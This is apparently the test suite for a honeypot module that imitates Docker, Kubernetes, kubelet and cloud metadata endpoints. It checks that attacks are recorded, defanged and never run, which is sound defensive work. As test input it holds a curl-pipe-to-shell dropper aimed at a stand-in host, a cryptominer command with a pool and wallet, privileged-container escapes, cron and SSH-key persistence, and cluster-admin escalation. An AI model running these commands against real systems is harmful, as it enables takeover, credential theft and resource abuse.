"""The cloud and container decoys (cloudpot.py): Docker API, Kubernetes API and kubelet, instance metadata,
Jenkins, Gitea and GitLab. Nothing here talks to a real service; every request is built in-process.

Strings a scanner or a person could mistake for the real thing (download one-liners, miner names, key-shaped
text) are put together from pieces, so this file never holds them whole."""
from __future__ import annotations

import asyncio
import base64
import json
import re
import unittest
from pathlib import Path
from unittest import mock

from uninvited import cloudpot, honeytrap, payload
from uninvited.core import Knock
from uninvited.listeners import HttpListener

ROOT = Path(__file__).resolve().parent.parent
SOURCE = (ROOT / "uninvited" / "cloudpot.py").read_text(encoding="utf-8")

PEER = "203.0.113.50"
OTHER = "203.0.113.51"
NOW = 1_800_000_000.0

MINER = "xm" + "rig"
POOL = "strat" + "um+tcp://pool.minemesh.net:3333"
WALLET = "4A" + "B" * 93
DL = "cu" + "rl -s ht" + "tp://dl.cdn-mirror.net/a.sh | s" + "h"
DL_URL = "ht" + "tp://dl.cdn-mirror.net/a.sh"


def call(surface, method, path, headers=None, body=b"", peer=PEER):
    status, head, out, rec = cloudpot.handle(surface, method, path, headers or {}, body, peer)
    return status, head, out, rec


def jcall(surface, method, path, headers=None, body=None, peer=PEER):
    raw = b"" if body is None else (body if isinstance(body, bytes) else json.dumps(body).encode())
    status, head, out, rec = call(surface, method, path, headers, raw, peer)
    try:
        doc = json.loads(out.decode()) if out else None
    except ValueError:
        doc = None
    return status, dict(head), doc, rec


def create(body, peer=PEER, pull=True):
    """Pull the image, then create the container, the way a docker client does."""
    if pull:
        image = body.get("Image", "")
        call("docker", "POST", "/images/create?fromImage=" + image, peer=peer)
    return jcall("docker", "POST", "/containers/create", body=body, peer=peer)


class Fixed(unittest.TestCase):
    """Fixed clock, no visitors remembered."""

    def setUp(self):
        self.addCleanup(setattr, cloudpot, "clock", cloudpot.clock)
        cloudpot.clock = lambda: NOW
        cloudpot.reset()


class SourceTests(unittest.TestCase):
    def test_the_module_cannot_reach_the_network_or_run_anything(self):
        for banned in ("import socket", "import subprocess", "import os", "urllib.request", "import requests",
                       "http.client", "import asyncio", "import ssl", "os.system", "eval(", "exec(", "open(",
                       "__import__", "pickle", "marshal", "builtins"):
            self.assertNotIn(banned, SOURCE, banned)

    def test_no_em_dash_no_private_strings_no_attribution(self):
        self.assertNotIn(chr(0x2014), SOURCE)
        # built from pieces so this file does not hold them either
        for private in ("10.66.", "@" + "gmail", "sensor-acct", "Ah" + "mad", "Co-Auth" + "ored", "Cla" + "ude"):
            self.assertNotIn(private, SOURCE, private)

    def test_no_key_shaped_text_is_written_whole(self):
        for pattern in (r"\b(?:AKIA|ASIA)[A-Z2-7]{16}\b", r"glpat-[A-Za-z0-9_-]{20}", r"ya29\.[A-Za-z0-9_-]{20}",
                        r"eyJ[A-Za-z0-9_-]{20}", r"BEGIN [A-Z ]*PRIVATE KEY", r"\bghp_[A-Za-z0-9]{30}"):
            self.assertIsNone(re.search(pattern, SOURCE), pattern)

    def test_the_planted_secrets_are_key_shaped_and_stable(self):
        self.assertRegex(cloudpot.META_ID, r"^ASIA[A-Z2-7]{16}$")
        self.assertRegex(cloudpot.ENV_AWS_ID, r"^AKIA[A-Z2-7]{16}$")
        self.assertEqual(len(cloudpot.META_SECRET), 40)
        self.assertTrue(cloudpot.META_TOKEN.startswith("IQoJb3JpZ2luX2VjE"))
        self.assertEqual(cloudpot.KUBE_TOKEN.count("."), 2)
        values = [v for v, _ in cloudpot.SECRETS]
        self.assertEqual(len(values), len(set(values)))
        self.assertTrue(all(len(v) >= 14 for v in values))
        self.assertEqual(cloudpot.META_ID[4:], cloudpot._stable("meta-id", 16, cloudpot.B32))      # derived, never typed


class DockerTests(Fixed):
    def test_ping_looks_like_docker(self):
        status, head, body, _rec = call("docker", "GET", "/_ping")
        h = dict(head)
        self.assertEqual((status, body), (200, b"OK"))
        self.assertEqual(h["Api-Version"], "1.43")
        self.assertEqual(h["Server"], "Docker/24.0.7 (linux)")
        self.assertEqual(h["Docker-Experimental"], "false")
        self.assertEqual(h["Swarm"], "inactive")
        names = [k for k, _ in head]
        self.assertLess(names.index("Server"), names.index("Date"))
        self.assertEqual(names[-1], "Content-Length")

    def test_version_and_prefix(self):
        status, _, doc, rec = jcall("docker", "GET", "/v1.41/version")
        self.assertEqual(status, 200)
        self.assertEqual(doc["Version"], "24.0.7")
        self.assertEqual(doc["ApiVersion"], "1.43")
        self.assertEqual(rec["detail"]["version"], "1.41")
        self.assertIn("Ubuntu", json.dumps(jcall("docker", "GET", "/info")[2]))

    def test_a_client_too_new_or_too_old_is_told_like_the_daemon_tells_it(self):
        status, _, doc, _ = jcall("docker", "GET", "/v1.99/version")
        self.assertEqual(status, 400)
        self.assertEqual(doc["message"], "client version 1.99 is too new. Maximum supported API version is 1.43")
        status, _, doc, _ = jcall("docker", "GET", "/v1.9/version")
        self.assertEqual(status, 400)
        self.assertIn("too old", doc["message"])

    def test_info_advertises_a_big_machine_and_warns_about_the_open_api(self):
        _, _, doc, _ = jcall("docker", "GET", "/info")
        self.assertEqual(doc["NCPU"], 16)
        self.assertGreater(doc["MemTotal"], 60 * 10 ** 9)
        self.assertIn("without encryption", doc["Warnings"][0])
        self.assertEqual(doc["Swarm"]["LocalNodeState"], "inactive")

    def test_lists_show_the_invented_estate(self):
        _, _, rows, rec = jcall("docker", "GET", "/containers/json")
        names = {r["Names"][0] for r in rows}
        self.assertEqual(names, {"/registry", "/nginx-proxy", "/orders-api", "/orders-db"})
        self.assertEqual(rec["purpose"], "reconnaissance")
        _, _, images, _ = jcall("docker", "GET", "/images/json")
        self.assertIn("alpine:latest", [t for i in images for t in i["RepoTags"]])
        self.assertEqual(jcall("docker", "GET", "/swarm")[0], 503)
        self.assertEqual(jcall("docker", "GET", "/nope")[2], {"message": "page not found"})

    def test_the_orders_container_leaks_an_environment_with_planted_secrets(self):
        _, _, row, rec = jcall("docker", "GET", "/containers/orders-api/json")
        env = " ".join(row["Config"]["Env"])
        self.assertIn(cloudpot.ENV_AWS_ID, env)
        self.assertIn(cloudpot.ORDERS_DB_PASSWORD, env)
        # the record never holds the planted values
        self.assertNotIn(cloudpot.ORDERS_DB_PASSWORD, json.dumps(rec, default=str))

    def test_create_needs_the_image_first_like_a_real_daemon(self):
        status, _, doc, rec = jcall("docker", "POST", "/containers/create", body={"Image": "evil/box"})
        self.assertEqual(status, 404)
        self.assertEqual(doc["message"], "No such image: evil/box:latest")
        self.assertEqual(rec["detail"]["container"]["image"], "evil/box")        # the attempt is still recorded
        status, _, doc, _ = create({"Image": "evil/box"})
        self.assertEqual(status, 201)
        self.assertRegex(doc["Id"], r"^[0-9a-f]{64}$")

    def test_a_pull_streams_progress_and_records_a_registry_as_a_defanged_link(self):
        status, _head, body, rec = call("docker", "POST", "/images/create?fromImage=10.9.9.9:5000/team/tool&tag=v1")
        self.assertEqual(status, 200)
        lines = [json.loads(x) for x in body.decode().split("\r\n") if x]
        self.assertTrue(lines[0]["status"].startswith("Pulling from"))
        self.assertTrue(lines[-1]["status"].startswith("Status: Downloaded newer image"))
        self.assertEqual(rec["exploit"], "Docker Image Pull")
        self.assertEqual(rec["detail"]["registry"], "10[.]9[.]9[.]9:5000")
        self.assertEqual(rec["fetch"][0]["tool"], "docker pull")
        self.assertNotIn("http", json.dumps(rec["fetch"]))
        self.assertEqual(rec["fetch"][0]["size"], 0)

    def test_an_import_from_a_url_is_recorded_never_fetched(self):
        _status, _, _body, rec = call("docker", "POST", "/images/create?fromSrc=" + DL_URL)
        self.assertEqual(rec["exploit"], "Docker Image Import")
        self.assertEqual(rec["purpose"], "malware delivery")
        self.assertEqual(rec["fetch"][0]["url"], "hxxp://dl[.]cdn-mirror[.]net/a[.]sh")
        shown = {k: v for k, v in rec["detail"].items() if k != "droppers"}        # that list is the canonical form campaigns reads
        self.assertNotIn("ht" + "tp", json.dumps(shown, default=str) + json.dumps(rec["lines"]))
        self.assertTrue(rec["droppers"])

    def test_a_miner_image_and_command_read_as_a_cryptojacker(self):
        _, _, _, pull = jcall("docker", "POST", f"/images/create?fromImage=evilhub/{MINER}")
        self.assertEqual(pull["exploit"], "Docker Cryptominer Image Pull")
        self.assertEqual(pull["purpose"], "resource abuse")
        cmd = ["sh", "-c", f"./{MINER} -o {POOL} -u {WALLET} --donate-level 1"]
        status, _, _doc, rec = create({"Image": f"evilhub/{MINER}", "Cmd": cmd, "HostConfig": {"NetworkMode": "host"}})
        self.assertEqual(status, 201)
        self.assertEqual(rec["exploit"], "Docker Cryptominer Deploy")
        self.assertEqual(rec["purpose"], "resource abuse")
        self.assertIn("miner", rec["detail"]["intents"])
        self.assertEqual(rec["detail"]["pools"], ["stratum://pool[.]minemesh[.]net:3333"])
        self.assertEqual(rec["detail"]["wallets"], [WALLET])
        self.assertIn("host network", rec["detail"]["container"]["flags"])
        self.assertIn(("flags", "host network"), rec["lines"])

    def test_a_privileged_container_with_the_host_mounted_reads_as_an_escape(self):
        cmd = ["nsenter", "-t", "1", "-m", "-u", "-i", "-n", "-p", "sh"]
        body = {"Image": "alpine", "Cmd": cmd,
                "HostConfig": {"Privileged": True, "PidMode": "host", "Binds": ["/:/host", "/var/run/docker.sock:/s"]}}
        status, _, _doc, rec = create(body)
        self.assertEqual(status, 201)
        self.assertEqual(rec["exploit"], "Docker Container Escape Attempt")
        flags = rec["detail"]["container"]["flags"]
        for flag in ("privileged", "host root mounted", "docker socket mounted", "host pid"):
            self.assertIn(flag, flags)
        self.assertIn("escape", rec["detail"]["intents"])
        self.assertGreaterEqual(rec["detail"]["container"]["risk"], 9)

    def test_binds_in_the_mounts_form_count_too_and_a_cut_off_body_still_reads(self):
        body = {"Image": "alpine", "HostConfig": {"Mounts": [{"Type": "bind", "Source": "/", "Target": "/h"}],
                                                   "CapAdd": ["SYS_ADMIN"], "SecurityOpt": ["apparmor=unconfined"]}}
        _, _, _, rec = create(body)
        self.assertIn("host root mounted", rec["detail"]["container"]["flags"])
        self.assertIn("caps SYS_ADMIN", rec["detail"]["container"]["flags"])
        self.assertIn("security unconfined", rec["detail"]["container"]["flags"])
        whole = json.dumps({"Image": "alpine", "Cmd": ["sh", "-c", "id"],
                            "HostConfig": {"Privileged": True, "Binds": ["/:/host"], "Pad": "x" * 6000}})
        cut = whole[:3000].encode()                                  # what a 4 KB capture would keep
        rec = call("docker", "POST", "/containers/create", {}, cut)[3]
        self.assertEqual(rec["detail"]["container"]["image"], "alpine")
        self.assertIn("privileged", rec["detail"]["container"]["flags"])

    def test_a_dropper_command_is_named_and_defanged(self):
        _, _, _, rec = create({"Image": "alpine", "Cmd": ["sh", "-c", DL]})
        self.assertEqual(rec["exploit"], "Malware Dropper Command")
        self.assertEqual(rec["purpose"], "malware delivery")
        self.assertIn("download", rec["detail"]["intents"])
        self.assertEqual(rec["fetch"][0]["url"], "hxxp://dl[.]cdn-mirror[.]net/a[.]sh")
        self.assertEqual(rec["fetch"][0]["file"], "a.sh")
        self.assertNotIn("ht" + "tp://", json.dumps(rec["detail"]["container"]) + json.dumps(rec["lines"]))
        self.assertEqual(rec["droppers"][0].host, "dl.cdn-mirror.net")

    def test_persistence_in_a_command_is_recorded_like_a_shell_step(self):
        cmd = ["sh", "-c", "echo '* * * * * root x' >> /etc/cron.d/job; echo k >> /root/.ssh/authorized_keys"]
        _, _, _, rec = create({"Image": "alpine", "Cmd": cmd, "HostConfig": {"Binds": ["/:/h"]}})
        kinds = {p["kind"] for p in rec["persist"]}
        self.assertEqual(kinds, {"cron", "ssh key"})
        self.assertEqual(rec["detail"]["persist"], rec["persist"])

    def test_the_created_container_lives_in_the_visitors_lists_and_starts(self):
        _, _, doc, _ = create({"Image": "alpine", "Cmd": ["sh"]})
        cid = doc["Id"]
        _, _, rows, _ = jcall("docker", "GET", "/containers/json?all=1")
        self.assertIn(cid, [r["Id"] for r in rows])
        self.assertNotIn(cid, [r["Id"] for r in jcall("docker", "GET", "/containers/json")[2]])
        status, _, _, rec = call("docker", "POST", f"/containers/{cid}/start")
        self.assertEqual(status, 204)
        self.assertEqual(rec["exploit"], "Docker Container Start")
        _, _, row, _ = jcall("docker", "GET", f"/containers/{cid[:12]}/json")
        self.assertTrue(row["State"]["Running"])
        self.assertIn(cid, [r["Id"] for r in jcall("docker", "GET", "/containers/json")[2]])
        # another visitor does not see it
        self.assertNotIn(cid, [r["Id"] for r in jcall("docker", "GET", "/containers/json?all=1", peer=OTHER)[2]])
        self.assertEqual(jcall("docker", "GET", f"/containers/{cid}/json", peer=OTHER)[0], 404)

    def test_killing_a_baked_container_removes_it_for_that_visitor_only(self):
        status, _, _, rec = call("docker", "POST", "/containers/registry/kill")
        self.assertEqual((status, rec["exploit"]), (204, "Docker Container Kill"))
        names = {r["Names"][0] for r in jcall("docker", "GET", "/containers/json?all=1")[2]}
        self.assertNotIn("/registry", names)
        names = {r["Names"][0] for r in jcall("docker", "GET", "/containers/json?all=1", peer=OTHER)[2]}
        self.assertIn("/registry", names)
        _, _, _, rec = call("docker", "DELETE", "/containers/nginx-proxy?force=1")
        self.assertEqual(rec["exploit"], "Docker Container Delete")

    def test_exec_flow_answers_a_few_harmless_commands_and_nothing_else(self):
        status, _, doc, rec = jcall("docker", "POST", "/containers/orders-api/exec",
                                    body={"Cmd": ["sh", "-c", "id; hostname"], "AttachStdout": True})
        self.assertEqual(status, 201)
        self.assertEqual(rec["exploit"], "Docker Exec")
        eid = doc["Id"]
        status, head, body, rec = call("docker", "POST", f"/exec/{eid}/start", body=b'{"Detach":false}')
        self.assertEqual(status, 200)
        self.assertEqual(dict(head)["Content-Type"], "application/vnd.docker.raw-stream")
        self.assertEqual(body[0], 1)                                          # stdout frame header
        self.assertIn(b"uid=0(root)", body)
        self.assertIn(b"orders-api"[:0] + cloudpot._docker_baked_id("orders-api")[:12].encode(), body)
        # stage97: any other command is answered by the pretend Linux shell (invented files, nothing is run)
        _, _, doc, _ = jcall("docker", "POST", "/containers/orders-api/exec", body={"Cmd": ["cat", "/etc/shadow"]})
        _, _, body, rec = call("docker", "POST", f"/exec/{doc['Id']}/start")
        self.assertIn(b"root:", body)
        self.assertEqual(rec["detail"]["shell"][0]["cmd"], "cat /etc/shadow")
        _, _, doc, _ = jcall("docker", "POST", "/containers/orders-api/exec", body={"Cmd": ["nosuchprogram97"]})
        _, _, body, _ = call("docker", "POST", f"/exec/{doc['Id']}/start")
        self.assertIn(b"command not found", body)
        self.assertEqual(jcall("docker", "POST", "/exec/deadbeef/start")[0], 404)

    def test_an_upgrade_request_gets_the_hijack_reply(self):
        _, _, doc, _ = jcall("docker", "POST", "/containers/orders-api/exec", body={"Cmd": ["whoami"]})
        status, head, body, _ = call("docker", "POST", f"/exec/{doc['Id']}/start", {"upgrade": "tcp", "connection": "Upgrade"})
        self.assertEqual(status, 101)
        self.assertIn(("Upgrade", "tcp"), head)
        self.assertIn(b"root", body)
        self.assertTrue(cloudpot.render(status, head, body).startswith(b"HTTP/1.1 101 UPGRADED\r\n"))

    def test_logs_and_archive(self):
        _, _, doc, _ = create({"Image": "alpine", "Cmd": ["echo", "hello"]})
        _, _, body, _ = call("docker", "GET", f"/containers/{doc['Id']}/logs?stdout=1")
        self.assertEqual(body[8:], b"hello\n")
        status, _, _doc2, rec = jcall("docker", "GET", f"/containers/{doc['Id']}/archive?path=/etc/shadow")
        self.assertEqual(status, 404)
        self.assertEqual(rec["detail"]["file"], "/etc/shadow")

    def test_a_registry_login_never_succeeds_and_the_login_is_kept(self):
        body = {"username": "deploy", "password": "hunter2", "serveraddress": "registry.example.org"}
        status, _, doc, rec = jcall("docker", "POST", "/auth", body=body)
        self.assertEqual(status, 500)
        self.assertIn("unauthorized: incorrect username or password", doc["message"])
        self.assertEqual((rec["username"], rec["password"]), ("deploy", "hunter2"))
        self.assertEqual(rec["exploit"], "Docker Registry Login Attempt")
        self.assertEqual(rec["purpose"], "credential access")

    def test_the_planted_registry_password_is_flagged_and_never_stored(self):
        body = {"username": cloudpot.REGISTRY_USER, "password": cloudpot.REGISTRY_PASSWORD}
        _, _, _, rec = jcall("docker", "POST", "/auth", body=body)
        self.assertEqual(rec["honey"], "registry password")
        self.assertEqual(rec["password"], "[registry password]")
        self.assertEqual(rec["detail"]["honey_reuse"], {"what": "registry password", "where": "CLOUD"})
        self.assertIn(("honey", "registry password"), rec["lines"])
        self.assertNotIn(cloudpot.REGISTRY_PASSWORD, json.dumps(rec, default=str))
        # the same login inside a pull header
        auth = base64.urlsafe_b64encode(json.dumps(body).encode()).decode()
        rec = call("docker", "POST", "/images/create?fromImage=alpine", {"x-registry-auth": auth})[3]
        self.assertEqual(rec["honey"], "registry password")
        self.assertEqual(rec["password"], "[registry password]")
        self.assertNotIn(cloudpot.REGISTRY_PASSWORD, json.dumps(rec, default=str))

    def test_a_planted_value_inside_a_command_is_scrubbed_from_the_record(self):
        cmd = ["sh", "-c", f"export K={cloudpot.ENV_AWS_SECRET}; id"]
        _, _, _, rec = create({"Image": "alpine", "Cmd": cmd})
        self.assertEqual(rec["honey"], "container env AWS key")
        self.assertNotIn(cloudpot.ENV_AWS_SECRET, json.dumps(rec, default=str))
        self.assertIn("[planted]", rec["detail"]["command"])

    def test_head_has_no_body_but_the_same_length(self):
        _, head_get, body, _ = call("docker", "GET", "/version")
        status, head, empty, _ = call("docker", "HEAD", "/version")
        self.assertEqual((status, empty), (200, b""))
        self.assertEqual(dict(head)["Content-Length"], str(len(body)))
        self.assertEqual(dict(head)["Content-Length"], dict(head_get)["Content-Length"])


class KubeTests(Fixed):
    def test_an_anonymous_client_reads_the_whole_cluster(self):
        _status, head, doc, _rec = jcall("kube", "GET", "/version")
        self.assertEqual(doc["gitVersion"], "v1.28.4")
        h = dict(head)
        self.assertIn("Audit-Id", h)
        self.assertNotIn("Server", h)                                          # kube-apiserver sends none
        self.assertEqual(h["Cache-Control"], "no-cache, private")
        self.assertEqual(jcall("kube", "GET", "/healthz")[0], 200)
        self.assertEqual(call("kube", "GET", "/healthz")[2], b"ok")
        _, _, doc, _ = jcall("kube", "GET", "/api/v1/namespaces")
        self.assertEqual({i["metadata"]["name"] for i in doc["items"]},
                         {"default", "kube-system", "kube-public", "kube-node-lease", "production"})
        self.assertEqual(doc["kind"], "NamespaceList")
        _, _, nodes, _ = jcall("kube", "GET", "/api/v1/nodes")
        self.assertEqual(nodes["items"][0]["status"]["nodeInfo"]["kubeletVersion"], "v1.28.4")
        self.assertEqual(jcall("kube", "GET", "/api")[2]["versions"], ["v1"])
        self.assertIn("/api/v1", jcall("kube", "GET", "/")[2]["paths"])

    def test_listing_secrets_hands_over_the_bait_and_is_named_for_it(self):
        _, _, doc, rec = jcall("kube", "GET", "/api/v1/secrets")
        self.assertEqual(rec["exploit"], "Kubernetes Secrets Read")
        self.assertEqual(rec["purpose"], "credential access")
        by_name = {i["metadata"]["name"]: i for i in doc["items"]}
        self.assertIn("db-credentials", by_name)
        token = base64.b64decode(by_name["orders-api-token"]["data"]["token"]).decode()
        self.assertEqual(token, cloudpot.KUBE_TOKEN)
        pull = json.loads(base64.b64decode(by_name["registry-pull"]["data"][".dockerconfigjson"]))
        self.assertEqual(pull["auths"][cloudpot.REGISTRY]["password"], cloudpot.REGISTRY_PASSWORD)
        boot = [n for n in by_name if n.startswith("bootstrap-token-")]
        self.assertEqual(len(boot), 1)
        self.assertEqual(base64.b64decode(by_name[boot[0]]["data"]["token-secret"]).decode(), cloudpot.BOOT_SECRET)
        _, _, one, rec = jcall("kube", "GET", "/api/v1/namespaces/default/secrets/db-credentials")
        self.assertEqual(one["type"], "Opaque")
        self.assertEqual(rec["detail"]["secret_type"], "Opaque")
        self.assertEqual(jcall("kube", "GET", "/api/v1/namespaces/default/secrets/nope")[2]["reason"], "NotFound")

    def test_reading_a_secret_does_not_put_its_values_in_the_record(self):
        _, _, _, rec = jcall("kube", "GET", "/api/v1/secrets")
        text = json.dumps(rec, default=str)
        for value in (cloudpot.KUBE_TOKEN, cloudpot.REGISTRY_PASSWORD, cloudpot.ORDERS_DB_PASSWORD, cloudpot.BOOT_SECRET):
            self.assertNotIn(value, text)

    def test_pods_carry_an_environment_with_a_planted_login(self):
        _, _, doc, _ = jcall("kube", "GET", "/api/v1/namespaces/default/pods")
        env = json.dumps(doc["items"][0]["spec"]["containers"][0]["env"])
        self.assertIn(cloudpot.ORDERS_DB_PASSWORD, env)
        _, _, pods, _ = jcall("kube", "GET", "/api/v1/pods")
        self.assertEqual(len(pods["items"]), 5)

    def test_a_privileged_pod_with_a_host_path_is_created_in_the_visitors_view(self):
        pod = {"apiVersion": "v1", "kind": "Pod", "metadata": {"name": "dbg"},
               "spec": {"hostPID": True, "hostNetwork": True,
                        "containers": [{"name": "c", "image": "alpine", "command": ["nsenter", "-t", "1", "-m", "sh"],
                                        "securityContext": {"privileged": True}}],
                        "volumes": [{"name": "h", "hostPath": {"path": "/"}}]}}
        status, _, doc, rec = jcall("kube", "POST", "/api/v1/namespaces/default/pods", body=pod)
        self.assertEqual(status, 201)
        self.assertEqual(doc["metadata"]["name"], "dbg")
        self.assertEqual(doc["status"]["phase"], "Pending")
        self.assertRegex(doc["metadata"]["uid"], r"^[0-9a-f-]{36}$")
        self.assertEqual(rec["exploit"], "Kubernetes Privileged Pod Create")
        for flag in ("privileged", "host root mounted", "host pid", "host network"):
            self.assertIn(flag, rec["detail"]["workload"]["flags"])
        _, _, pods, _ = jcall("kube", "GET", "/api/v1/namespaces/default/pods")
        self.assertIn("dbg", [p["metadata"]["name"] for p in pods["items"]])
        _, _, pods, _ = jcall("kube", "GET", "/api/v1/namespaces/default/pods", peer=OTHER)
        self.assertNotIn("dbg", [p["metadata"]["name"] for p in pods["items"]])
        # and the kubelet shows it too, for that visitor
        self.assertIn("dbg", json.dumps(jcall("kubelet", "GET", "/pods")[2]))

    def test_a_deployment_that_mines_and_a_cronjob_that_downloads(self):
        dep = {"kind": "Deployment", "metadata": {"name": "worker"},
               "spec": {"template": {"spec": {"containers": [{"name": "w", "image": MINER + "/" + MINER, "args": ["-o", POOL]}]}}}}
        _, _, _, rec = jcall("kube", "POST", "/apis/apps/v1/namespaces/default/deployments", body=dep)
        self.assertEqual(rec["exploit"], "Kubernetes Cryptominer Deploy")
        self.assertEqual(rec["detail"]["pools"], ["stratum://pool[.]minemesh[.]net:3333"])
        cj = {"kind": "CronJob", "metadata": {"name": "tick"}, "spec": {"jobTemplate": {"spec": {"template": {"spec": {
            "containers": [{"name": "x", "image": "alpine", "command": ["sh", "-c", DL]}]}}}}}}
        _, _, _, rec = jcall("kube", "POST", "/apis/batch/v1/namespaces/default/cronjobs", body=cj)
        self.assertEqual(rec["exploit"], "Malware Dropper Command")
        self.assertEqual(rec["fetch"][0]["tool"], "kubectl")
        self.assertNotIn("ht" + "tp", json.dumps(rec["fetch"]))

    def test_binding_cluster_admin_is_named_as_escalation(self):
        crb = {"kind": "ClusterRoleBinding", "metadata": {"name": "x"},
               "roleRef": {"kind": "ClusterRole", "name": "cluster-admin"},
               "subjects": [{"kind": "ServiceAccount", "name": "default", "namespace": "default"}]}
        status, _, _, rec = jcall("kube", "POST", "/apis/rbac.authorization.k8s.io/v1/clusterrolebindings", body=crb)
        self.assertEqual(status, 201)
        self.assertEqual(rec["exploit"], "Kubernetes RBAC Escalation")
        self.assertEqual(rec["detail"]["role"], "cluster-admin")
        self.assertEqual(rec["detail"]["bound"], ["ServiceAccount:default"])

    def test_exec_is_refused_like_a_plain_request_and_the_command_is_kept(self):
        q = "command=sh&command=-c&command=" + DL.replace(" ", "%20").replace("|", "%7C") + "&stdout=true"
        status, _, doc, rec = jcall("kube", "POST", f"/api/v1/namespaces/default/pods/orders-api-6d8f7c9b5-kq2xv/exec?{q}")
        self.assertEqual((status, doc["message"]), (400, "Upgrade request required"))
        self.assertEqual(rec["exploit"], "Kubernetes Exec Attempt")
        self.assertIn("download", rec["detail"]["intents"])
        self.assertEqual(rec["fetch"][0]["url"], "hxxp://dl[.]cdn-mirror[.]net/a[.]sh")

    def test_unknown_and_wrong_method_answers_are_status_objects(self):
        status, _, doc, _ = jcall("kube", "GET", "/api/v1/nothing")
        self.assertEqual((status, doc["kind"], doc["reason"]), (404, "Status", "NotFound"))
        status, _, doc, _ = jcall("kube", "PUT", "/api/v1/namespaces/default/pods")
        self.assertEqual((status, doc["reason"]), (405, "MethodNotAllowed"))
        self.assertEqual(jcall("kube", "GET", "/api/v1/namespaces/default/pods/ghost")[0], 404)

    def test_the_planted_service_account_token_is_flagged_when_presented(self):
        _, _, _, rec = jcall("kube", "GET", "/api/v1/pods", {"authorization": "Bearer " + cloudpot.KUBE_TOKEN})
        self.assertEqual(rec["honey"], "kube service-account token")
        self.assertNotIn(cloudpot.KUBE_TOKEN, json.dumps(rec, default=str))
        _, _, _, rec = jcall("kube", "GET", "/api/v1/pods", {"authorization": "Bearer something.else.entirely"})
        self.assertIsNone(rec["honey"])
        self.assertNotIn("honey_reuse", rec["detail"])

    def test_the_join_token_is_flagged_in_a_body(self):
        body = json.dumps({"token": f"{cloudpot.BOOT_ID}.{cloudpot.BOOT_SECRET}"}).encode()
        _, _, _, rec = call("kube", "POST", "/api/v1/namespaces/default/configmaps", body=body)
        self.assertEqual(rec["honey"], "kube join token")


class KubeletTests(Fixed):
    POD = "orders-api-6d8f7c9b5-kq2xv"

    def test_lists_and_health(self):
        self.assertEqual(call("kubelet", "GET", "/healthz")[2], b"ok")
        _, head, body, _ = call("kubelet", "GET", "/pods")
        self.assertEqual(json.loads(body)["kind"], "PodList")
        self.assertEqual([k for k, _ in head], ["Content-Type", "Date", "Content-Length"])

    def test_run_answers_a_harmless_command_and_records_the_rest(self):
        path = f"/run/default/{self.POD}/orders-api"
        status, _, out, rec = call("kubelet", "POST", path, body=b"cmd=id")
        self.assertEqual(status, 200)
        self.assertIn(b"uid=0(root)", out)
        self.assertEqual((rec["exploit"], rec["purpose"]), ("Kubelet Run Command", "remote code execution"))
        self.assertEqual(rec["detail"]["command"], "id")
        status, _, out, rec = call("kubelet", "POST", path, body=("cmd=" + DL.replace(" ", "+")).encode())
        self.assertEqual(out, b"")                                             # nothing ran, nothing printed
        self.assertEqual(rec["fetch"][0]["url"], "hxxp://dl[.]cdn-mirror[.]net/a[.]sh")
        self.assertNotIn("ht" + "tp", rec["detail"]["command"])

    def test_a_pod_that_does_not_exist_is_refused_but_still_recorded(self):
        status, _, _body, rec = call("kubelet", "POST", "/run/default/ghost/c", body=b"cmd=id")
        self.assertEqual(status, 404)
        self.assertEqual(rec["exploit"], "Kubelet Run Command")

    def test_the_four_part_path_with_a_uid_works(self):
        status, _, out, _ = call("kubelet", "POST", f"/run/default/{self.POD}/6f2b8a1c-1111-2222-3333-444455556666/orders-api",
                                 body=b"cmd=whoami")
        self.assertEqual((status, out), (200, b"root\n"))


class MetadataTests(Fixed):
    def test_imds_v2_token_then_v1_style_reads_both_work(self):
        status, head, token, _ = call("metadata", "PUT", "/latest/api/token", {"x-aws-ec2-metadata-token-ttl-seconds": "21600"})
        self.assertEqual(status, 200)
        self.assertEqual(dict(head)["X-Aws-Ec2-Metadata-Token-Ttl-Seconds"], "21600")
        self.assertGreater(len(token), 40)
        self.assertEqual(dict(head)["Server"], "EC2ws")
        status, _, body, rec = call("metadata", "GET", "/latest/meta-data/instance-id")
        self.assertEqual((status, rec["detail"]["imds"]), (200, "v1"))                 # no token needed: the bait
        self.assertRegex(body.decode(), r"^i-0[0-9a-f]{16}$")
        _, _, _, rec = call("metadata", "GET", "/latest/meta-data/instance-id", {"x-aws-ec2-metadata-token": token.decode()})
        self.assertEqual(rec["detail"]["imds"], "v2")
        self.assertEqual(call("metadata", "PUT", "/latest/api/token")[0], 400)
        self.assertEqual(call("metadata", "GET", "/latest/api/token")[0], 405)

    def test_the_role_and_its_credentials(self):
        _, _, listing, rec = call("metadata", "GET", "/latest/meta-data/iam/security-credentials/")
        self.assertEqual(listing, b"ci-runner-role")
        self.assertEqual(rec["exploit"], "Cloud Role Discovery")
        _status, _head, body, rec = call("metadata", "GET", "/latest/meta-data/iam/security-credentials/ci-runner-role")
        doc = json.loads(body)
        self.assertEqual(doc["Code"], "Success")
        self.assertEqual(doc["Type"], "AWS-HMAC")
        self.assertRegex(doc["AccessKeyId"], r"^ASIA[A-Z2-7]{16}$")
        self.assertEqual(len(doc["SecretAccessKey"]), 40)
        self.assertTrue(doc["Token"].startswith("IQoJb3JpZ2lu"))
        self.assertGreater(doc["Expiration"], doc["LastUpdated"])
        self.assertTrue(body.startswith(b'{\n  "Code" : "Success"'))                  # IMDS pretty-prints this way
        self.assertEqual((rec["exploit"], rec["purpose"]), ("Cloud Credential Theft", "credential access"))
        self.assertIn(("cloud", "aws role ci-runner-role"), rec["lines"])
        self.assertEqual(rec["detail"]["role"], "ci-runner-role")
        for value in (doc["AccessKeyId"], doc["SecretAccessKey"], doc["Token"]):
            self.assertNotIn(value, json.dumps(rec, default=str))
        self.assertEqual(call("metadata", "GET", "/latest/meta-data/iam/security-credentials/other")[0], 404)

    def test_user_data_is_a_boot_script_with_planted_logins(self):
        _, _, body, rec = call("metadata", "GET", "/latest/user-data")
        text = body.decode()
        self.assertTrue(text.startswith("#!/bin/bash"))
        self.assertIn(cloudpot.REGISTRY_PASSWORD, text)
        self.assertEqual(rec["exploit"], "Cloud User-Data Read")
        self.assertEqual(rec["purpose"], "config disclosure")

    def test_identity_document_and_tree(self):
        _, _, doc, _ = jcall("metadata", "GET", "/latest/dynamic/instance-identity/document")
        self.assertEqual(doc["region"], "eu-central-1")
        self.assertRegex(doc["accountId"], r"^\d{12}$")
        _, _, body, _ = call("metadata", "GET", "/latest/meta-data/")
        self.assertIn(b"iam/", body)
        self.assertEqual(call("metadata", "GET", "/latest/meta-data/nope")[0], 404)

